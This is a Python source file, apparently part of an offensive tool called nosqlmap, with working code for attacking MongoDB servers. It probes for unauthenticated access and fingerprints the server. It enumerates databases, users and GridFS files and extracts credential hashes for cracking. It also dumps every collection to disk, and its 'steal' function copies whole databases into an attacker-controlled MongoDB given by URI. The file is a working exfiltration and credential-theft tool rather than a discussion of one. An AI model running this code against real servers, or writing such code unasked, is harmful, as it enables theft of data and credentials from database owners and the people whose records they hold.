"""Direct MongoDB attacks: unauthenticated access, enumeration, hashes, dump, clone."""

from __future__ import annotations

import re
from pathlib import Path
from typing import Any

import gridfs
from bson import json_util
from pymongo import MongoClient
from pymongo.errors import (
    ConfigurationError,
    ConnectionFailure,
    OperationFailure,
    PyMongoError,
    ServerSelectionTimeoutError,
)
from rich.table import Table

from nosqlmap import output
from nosqlmap.db import crack as crackmod

SYSTEM_DBS = {"admin", "local", "config"}


def connect(host: str, port: int = 27017, username: str | None = None,
            password: str | None = None, auth_source: str = "admin",
            timeout: float = 5.0, tls: bool = False, **extra: Any) -> MongoClient:
    """Create a client. Nothing is sent until the first command."""
    ms = int(timeout * 1000)
    kwargs: dict[str, Any] = dict(
        host=host, port=port, serverSelectionTimeoutMS=ms, connectTimeoutMS=ms,
        socketTimeoutMS=ms, directConnection=True, tls=tls, appname="nosqlmap",
    )
    if username:
        kwargs.update(username=username, password=password or "", authSource=auth_source)
    kwargs.update(extra)
    return MongoClient(**kwargs)


def check_access(host: str, port: int = 27017, username: str | None = None,
                 password: str | None = None, auth_source: str = "admin",
                 timeout: float = 5.0) -> dict[str, Any]:
    """Classify a server as ``open``, ``auth_required``, ``auth_failed``, ``error`` or ``unreachable``."""
    result: dict[str, Any] = {"service": "mongodb", "host": host, "port": port,
                              "status": "unreachable", "version": None}
    client = connect(host, port, username, password, auth_source, timeout)
    try:
        hello = client.admin.command("isMaster")  # allowed pre-auth on every version
        result["wire_version"] = hello.get("maxWireVersion")
        client.admin.command("ping")  # forces authentication when credentials were given
        try:
            result["version"] = client.admin.command("buildInfo").get("version")
        except OperationFailure:
            pass
        try:
            result["databases"] = client.list_database_names()
            result["status"] = "open"
        except OperationFailure as exc:
            result["status"] = "auth_required" if _is_auth_error(exc) else "error"
            result["detail"] = str(exc.details.get("errmsg") if exc.details else exc)
    except OperationFailure as exc:
        result["status"] = "auth_failed" if _is_auth_error(exc) else "error"
        result["detail"] = str(exc)
    except (ServerSelectionTimeoutError, ConnectionFailure, ConfigurationError) as exc:
        result["detail"] = str(exc).split(",")[0]
    finally:
        client.close()
    return result


def _is_auth_error(exc: OperationFailure) -> bool:
    msg = str(exc).lower()
    return exc.code in (13, 18) or "auth" in msg or "unauthorized" in msg or "need to login" in msg


def _try(client: MongoClient, cmd: Any, db: str = "admin", **kw: Any) -> dict[str, Any] | None:
    try:
        return client[db].command(cmd, **kw)
    except PyMongoError as exc:
        output.debug(f"{cmd!r} failed: {exc}")
        return None


def server_info(client: MongoClient) -> dict[str, Any]:
    """Version, platform and JS engine details, gathered from whatever commands are allowed."""
    info: dict[str, Any] = {}
    build = _try(client, "buildInfo") or {}
    info["version"] = build.get("version")
    info["git_version"] = build.get("gitVersion")
    info["bits"] = build.get("bits")
    info["debug"] = build.get("debug")
    info["js_engine"] = build.get("javascriptEngine")
    info["modules"] = build.get("modules")
    env = build.get("buildEnvironment") or {}
    info["build_os"] = env.get("target_os") or env.get("distmod")
    info["build_arch"] = env.get("target_arch")
    info["openssl"] = (build.get("openssl") or {}).get("running")

    host = _try(client, "hostInfo")
    if host:
        os_ = host.get("os") or {}
        info["os"] = " ".join(str(x) for x in (os_.get("name"), os_.get("version")) if x) or None
        info["hostname"] = (host.get("system") or {}).get("hostname")
        info["cpu_arch"] = (host.get("system") or {}).get("cpuArch")

    status = _try(client, "serverStatus")
    if status:
        info["process"] = status.get("process")
        info["uptime_s"] = status.get("uptime")
        info["connections"] = (status.get("connections") or {}).get("current")
        info["storage_engine"] = (status.get("storageEngine") or {}).get("name")

    opts = _try(client, "getCmdLineOpts")
    if opts:
        parsed = opts.get("parsed") or {}
        sec = parsed.get("security") or {}
        info["argv"] = opts.get("argv")
        info["authorization"] = sec.get("authorization", "disabled (no --auth)")
        if "javascriptEnabled" in sec:
            info["javascript_enabled"] = bool(sec["javascriptEnabled"])
        info["bind_ip"] = (parsed.get("net") or {}).get("bindIp")

    if "javascript_enabled" not in info:
        info["javascript_enabled"] = probe_javascript(client)
    return info


def probe_javascript(client: MongoClient) -> bool | None:
    """Detect server-side JS by running a harmless ``$where`` on an empty collection."""
    if (_try(client, "buildInfo") or {}).get("javascriptEngine") == "none":
        return False
    for db in ("test", "admin"):
        try:
            list(client[db]["nosqlmap_js_probe_nonexistent"].find({"$where": "true"}).limit(1))
            return True
        except OperationFailure as exc:
            msg = str(exc).lower()
            if "script" in msg or "javascript" in msg or exc.code == 2:
                return False
            if _is_auth_error(exc):
                continue
            output.debug(f"JS probe: {exc}")
            return None
        except PyMongoError:
            return None
    return None


def list_databases(client: MongoClient) -> list[dict[str, Any]]:
    try:
        return list(client.list_databases())
    except OperationFailure:
        # Users with per-db rights can still list what they're authorised for.
        res = _try(client, {"listDatabases": 1, "authorizedDatabases": True, "nameOnly": True})
        return (res or {}).get("databases", [])


def enumerate_dbs(client: MongoClient, dbs: list[str] | None = None,
                  count: bool = True) -> list[dict[str, Any]]:
    """Databases with their collections and (estimated) document counts."""
    result = []
    for d in list_databases(client):
        name = d["name"]
        if dbs and name not in dbs:
            continue
        entry: dict[str, Any] = {"name": name, "size_on_disk": d.get("sizeOnDisk"), "collections": []}
        try:
            colls = client[name].list_collection_names()
        except PyMongoError as exc:
            entry["error"] = str(exc)
            colls = []
        for c in sorted(colls):
            item: dict[str, Any] = {"name": c, "count": None}
            if count:
                try:
                    item["count"] = client[name][c].estimated_document_count()
                except PyMongoError:
                    pass
            entry["collections"].append(item)
        result.append(entry)
    return result


def list_users(client: MongoClient) -> list[dict[str, Any]]:
    """User docs with credentials, from ``admin.system.users`` or per-db ``usersInfo``."""
    users: dict[tuple[str, str], dict[str, Any]] = {}
    try:
        for u in client.admin["system.users"].find():
            users[(u.get("db", "admin"), u.get("user", ""))] = u
    except PyMongoError as exc:
        output.debug(f"admin.system.users not readable: {exc}")

    res = _try(client, {"usersInfo": {"forAllDBs": True}, "showCredentials": True})
    docs = (res or {}).get("users", [])
    if not docs:
        for d in list_databases(client):
            r = _try(client, {"usersInfo": 1, "showCredentials": True}, db=d["name"])
            docs.extend((r or {}).get("users", []))
    for u in docs:
        users.setdefault((u.get("db", ""), u.get("user", "")), u)

    # Pre-2.6 servers kept users per database with a 'pwd' field.
    if not users:
        for d in list_databases(client):
            try:
                for u in client[d["name"]]["system.users"].find():
                    users[(d["name"], u.get("user", ""))] = {**u, "db": d["name"]}
            except PyMongoError:
                pass
    return [_clean_user(u) for u in users.values()]


def _clean_user(u: dict[str, Any]) -> dict[str, Any]:
    roles = [f"{r.get('role')}@{r.get('db')}" for r in u.get("roles", []) if isinstance(r, dict)]
    return {
        "db": u.get("db"), "user": u.get("user"), "roles": roles,
        "mechanisms": u.get("mechanisms") or sorted((u.get("credentials") or {}).keys()),
        "credentials": u.get("credentials") or {}, "pwd": u.get("pwd"),
        "hashes": crackmod.records_from_mongo_user(u),
    }


def list_gridfs(client: MongoClient, dbs: list[str] | None = None,
                limit: int = 100) -> list[dict[str, Any]]:
    """GridFS buckets (``<bucket>.files`` collections) and their file listing."""
    found = []
    for d in list_databases(client):
        name = d["name"]
        if dbs and name not in dbs:
            continue
        try:
            colls = client[name].list_collection_names()
        except PyMongoError:
            continue
        for c in colls:
            if not c.endswith(".files") or c[: -len(".files")] + ".chunks" not in colls:
                continue
            bucket = c[: -len(".files")]
            files = []
            try:
                fs = gridfs.GridFSBucket(client[name], bucket_name=bucket)
                for f in fs.find().limit(limit):
                    files.append({"id": str(f._id), "filename": f.filename, "length": f.length,
                                  "upload_date": str(f.upload_date)})
            except PyMongoError as exc:
                output.debug(f"GridFS {name}.{bucket}: {exc}")
            found.append({"db": name, "bucket": bucket, "files": files})
    return found


def _safe(name: str) -> str:
    return re.sub(r"[^\w.-]", "_", name)


def dump(client: MongoClient, out_dir: str | Path, dbs: list[str] | None = None,
         collections: list[str] | None = None, limit: int | None = 1000,
         include_system: bool = False) -> list[dict[str, Any]]:
    """Write each collection as a JSON array (MongoDB extended JSON) to ``out_dir/<db>/<coll>.json``."""
    out = Path(out_dir)
    written = []
    for d in list_databases(client):
        name = d["name"]
        if dbs and name not in dbs:
            continue
        if not dbs and not include_system and name in ("local", "config"):
            continue
        try:
            colls = client[name].list_collection_names()
        except PyMongoError as exc:
            output.warn(f"can't list collections in {name}: {exc}")
            continue
        for c in sorted(colls):
            if collections and c not in collections:
                continue
            if c.startswith("system.") and not include_system and c != "system.users":
                continue
            path = out / _safe(name) / f"{_safe(c)}.json"
            path.parent.mkdir(parents=True, exist_ok=True)
            n = 0
            try:
                cursor = client[name][c].find()
                if limit:
                    cursor = cursor.limit(limit)
                with path.open("w", encoding="utf-8") as fh:
                    fh.write("[\n")
                    for doc in cursor:
                        if n:
                            fh.write(",\n")
                        fh.write(json_util.dumps(doc, json_options=json_util.RELAXED_JSON_OPTIONS))
                        n += 1
                    fh.write("\n]\n")
            except PyMongoError as exc:
                output.warn(f"dump of {name}.{c} failed: {exc}")
                continue
            written.append({"db": name, "collection": c, "documents": n, "path": str(path)})
            output.debug(f"dumped {n} docs from {name}.{c} -> {path}")
    return written


def steal(client: MongoClient, target_uri: str, dbs: list[str] | None = None,
          suffix: str = "_stolen", limit: int | None = None, batch: int = 500,
          timeout: float = 10.0) -> list[dict[str, Any]]:
    """Copy databases into an attacker-controlled MongoDB (client-side; ``copydb`` is gone since 4.2)."""
    ms = int(timeout * 1000)
    dest = MongoClient(target_uri, serverSelectionTimeoutMS=ms, connectTimeoutMS=ms)
    copied = []
    try:
        dest.admin.command("ping")
        for d in list_databases(client):
            name = d["name"]
            if (dbs and name not in dbs) or (not dbs and name in SYSTEM_DBS):
                continue
            for c in client[name].list_collection_names():
                if c.startswith("system."):
                    continue
                src, dst = client[name][c], dest[name + suffix][c]
                cursor = src.find().limit(limit) if limit else src.find()
                n, buf = 0, []
                for doc in cursor:
                    buf.append(doc)
                    if len(buf) >= batch:
                        dst.insert_many(buf, ordered=False)
                        n, buf = n + len(buf), []
                if buf:
                    dst.insert_many(buf, ordered=False)
                    n += len(buf)
                copied.append({"db": name, "collection": c, "documents": n,
                               "target": f"{name + suffix}.{c}"})
                output.info(f"copied {n} docs {name}.{c} -> {name + suffix}.{c}")
    finally:
        dest.close()
    return copied


# --- console rendering ------------------------------------------------------

def _print_info(info: dict[str, Any]) -> None:
    t = Table(title="Server info", show_header=False)
    for k, v in info.items():
        if v is not None and k != "argv":
            t.add_row(k, str(v))
    output.console.print(t)


def _print_enum(dbs: list[dict[str, Any]]) -> None:
    t = Table(title="Databases")
    t.add_column("Database")
    t.add_column("Collection")
    t.add_column("Docs", justify="right")
    for d in dbs:
        if not d["collections"]:
            t.add_row(d["name"], "-", "")
        for i, c in enumerate(d["collections"]):
            t.add_row(d["name"] if i == 0 else "", c["name"], "" if c["count"] is None else str(c["count"]))
    output.console.print(t)


def _print_users(users: list[dict[str, Any]]) -> None:
    t = Table(title="Users")
    for col in ("DB", "User", "Roles", "Mechanisms"):
        t.add_column(col)
    for u in users:
        t.add_row(str(u["db"]), str(u["user"]), ", ".join(u["roles"]), ", ".join(u["mechanisms"]))
    output.console.print(t)
    for u in users:
        for h in u["hashes"]:
            if h["type"] == "mongodb-cr":
                output.info(f"{u['user']}@{u['db']} MONGODB-CR {h['hash']}")
            else:
                output.info(f"{u['user']}@{u['db']} {h['type'].upper()} i={h['iterations']} "
                            f"salt={h['salt']} storedKey={h['stored_key']} serverKey={h['server_key']}")


def _print_gridfs(buckets: list[dict[str, Any]]) -> None:
    t = Table(title="GridFS")
    for col in ("DB", "Bucket", "File", "Size"):
        t.add_column(col)
    for b in buckets:
        for f in b["files"] or [{"filename": "-", "length": ""}]:
            t.add_row(b["db"], b["bucket"], str(f["filename"]), str(f["length"]))
    output.console.print(t)


def run(host: str, port: int = 27017, username: str | None = None,
        password: str | None = None, auth_source: str = "admin", timeout: float = 5.0,
        info: bool = True, enum: bool = True, users: bool = True, gridfs_enum: bool = False,
        dump_dir: str | None = None, limit: int | None = 1000, dbs: list[str] | None = None,
        collections: list[str] | None = None, steal_uri: str | None = None,
        crack_hashes: bool = False, wordlist: str | None = None, charset: str | None = None,
        max_len: int | None = None, json_out: str | None = None) -> dict[str, Any]:
    """Run the selected MongoDB attacks and return everything found as a dict."""
    report: dict[str, Any] = {"target": f"{host}:{port}"}
    output.info(f"checking MongoDB access on {host}:{port}")
    access = check_access(host, port, username, password, auth_source, timeout)
    report["access"] = access
    status = access["status"]
    if status == "unreachable":
        output.error(f"cannot connect: {access.get('detail')}")
        return _finish(report, json_out)
    if status == "auth_failed":
        output.error(f"authentication failed for '{username}': {access.get('detail')}")
        return _finish(report, json_out)
    if status == "open":
        how = f"as '{username}'" if username else "WITHOUT credentials"
        output.success(f"MongoDB {access.get('version') or '?'} accessible {how}")
    elif status == "auth_required":
        output.warn(f"MongoDB {access.get('version') or '?'} requires authentication; "
                    "continuing with whatever is allowed")
    else:
        output.warn(f"listDatabases failed ({access.get('detail')}); results may be partial")

    client = connect(host, port, username, password, auth_source, timeout)
    try:
        if info:
            report["server_info"] = server_info(client)
            _print_info(report["server_info"])
            if report["server_info"].get("javascript_enabled"):
                output.success("server-side JavaScript is ENABLED ($where / $function usable)")
        if enum:
            report["databases"] = enumerate_dbs(client, dbs)
            _print_enum(report["databases"])
        if users or crack_hashes:
            report["users"] = list_users(client)
            if report["users"]:
                _print_users(report["users"])
            else:
                output.warn("no users / credential hashes readable")
        if gridfs_enum:
            report["gridfs"] = list_gridfs(client, dbs)
            if report["gridfs"]:
                _print_gridfs(report["gridfs"])
            else:
                output.info("no GridFS buckets found")
        if dump_dir:
            report["dump"] = dump(client, dump_dir, dbs, collections, limit)
            total = sum(x["documents"] for x in report["dump"])
            output.success(f"dumped {total} documents from {len(report['dump'])} collections to {dump_dir}")
        if steal_uri:
            report["stolen"] = steal(client, steal_uri, dbs, limit=limit, timeout=timeout)
        if crack_hashes and report.get("users"):
            if not (wordlist or charset or max_len):
                output.warn("cracking needs a wordlist or a charset/max_len")
            else:
                records = [h for u in report["users"] for h in u["hashes"]]
                report["cracked"] = crackmod.run(records, wordlist, charset, max_len)
    except PyMongoError as exc:
        output.error(f"MongoDB error: {exc}")
        report["error"] = str(exc)
    finally:
        client.close()
    return _finish(report, json_out)


def _finish(report: dict[str, Any], json_out: str | None) -> dict[str, Any]:
    if json_out:
        Path(json_out).parent.mkdir(parents=True, exist_ok=True)
        Path(json_out).write_text(json_util.dumps(report, indent=2), encoding="utf-8")
        output.info(f"report written to {json_out}")
    return report


__all__ = ["connect", "check_access", "server_info", "probe_javascript", "list_databases",
           "enumerate_dbs", "list_users", "list_gridfs", "dump", "steal", "run"]
